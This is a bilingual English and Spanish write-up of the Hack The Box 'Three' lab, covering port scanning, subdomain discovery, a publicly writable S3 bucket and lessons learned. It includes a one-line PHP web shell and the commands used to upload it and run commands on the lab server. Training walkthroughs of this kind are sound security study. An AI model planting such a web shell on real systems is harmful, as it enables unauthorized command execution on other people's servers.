# Hack The Box — Three

## English

### Enumeration
- `nmap -p- --min-rate 1000` found only two open TCP ports: 22 (SSH) and 80 (HTTP). Scanning all ports first avoids missing services on uncommon ports.
- `nmap -sCV -p 22,80` identified OpenSSH and Apache with the site title "The Toppers". Version detection tells us what software we are facing before choosing a tool.
- `curl` on the home page and `grep` for the contact email revealed the domain `thetoppers.htb`. The email in the page is a clue to the real hostname.
- Added the domain to `/etc/hosts` so the name resolves to the machine IP without DNS.
- `gobuster vhost` with a subdomain wordlist discovered `s3.thetoppers.htb`. Virtual-host enumeration finds extra sites served by the same IP.

### Exploitation
- The `s3` subdomain answered like an Amazon S3 bucket. S3 is cloud file storage: buckets hold objects (files).
- Configured `awscli` with dummy credentials (`aws configure set`) and listed buckets with `aws --endpoint-url http://s3.thetoppers.htb s3 ls`. The bucket `thetoppers.htb` contained the website files, including `index.php`, so the bucket is writable and serves the site.
- Created a small PHP web shell (`system($_GET["cmd"])`) and uploaded it with `aws s3 cp`. Because Apache executes PHP, requesting `shell.php?cmd=id` ran commands as `www-data`.
- `find / -name flag.txt` located `/var/www/flag.txt`, and `cat` read the flag.

### What I learned
- A misconfigured, publicly writable S3 bucket that hosts a website lets anyone upload code the server will execute.
- Always check subdomains: the entry point was not the main site but the storage behind it.

---

## Español

### Enumeración
- `nmap -p- --min-rate 1000` encontró solo dos puertos TCP abiertos: 22 (SSH) y 80 (HTTP). Escanear todos los puertos primero evita perder servicios en puertos raros.
- `nmap -sCV -p 22,80` identificó OpenSSH y Apache con el título "The Toppers". La detección de versiones dice qué software hay antes de elegir herramienta.
- `curl` a la página y `grep` buscando el email de contacto revelaron el dominio `thetoppers.htb`. El email de la página es la pista del nombre real.
- Agregué el dominio a `/etc/hosts` para que el nombre resuelva a la IP de la máquina sin DNS.
- `gobuster vhost` con una lista de subdominios descubrió `s3.thetoppers.htb`. La enumeración de virtual hosts encuentra sitios extra servidos por la misma IP.

### Explotación
- El subdominio `s3` respondía como un bucket de Amazon S3. S3 es almacenamiento de archivos en la nube: los buckets guardan objetos (archivos).
- Configuré `awscli` con credenciales falsas (`aws configure set`) y listé los buckets con `aws --endpoint-url http://s3.thetoppers.htb s3 ls`. El bucket `thetoppers.htb` contenía los archivos de la web, incluido `index.php`: el bucket se puede escribir y sirve el sitio.
- Creé una shell PHP chica (`system($_GET["cmd"])`) y la subí con `aws s3 cp`. Como Apache ejecuta PHP, pedir `shell.php?cmd=id` corrió comandos como `www-data`.
- `find / -name flag.txt` ubicó `/var/www/flag.txt` y `cat` leyó la bandera.

### Lo que aprendí
- Un bucket S3 mal configurado, escribible por cualquiera y que aloja una web, deja subir código que el servidor ejecuta.
- Revisar siempre los subdominios: la entrada no era el sitio principal sino el almacenamiento detrás.
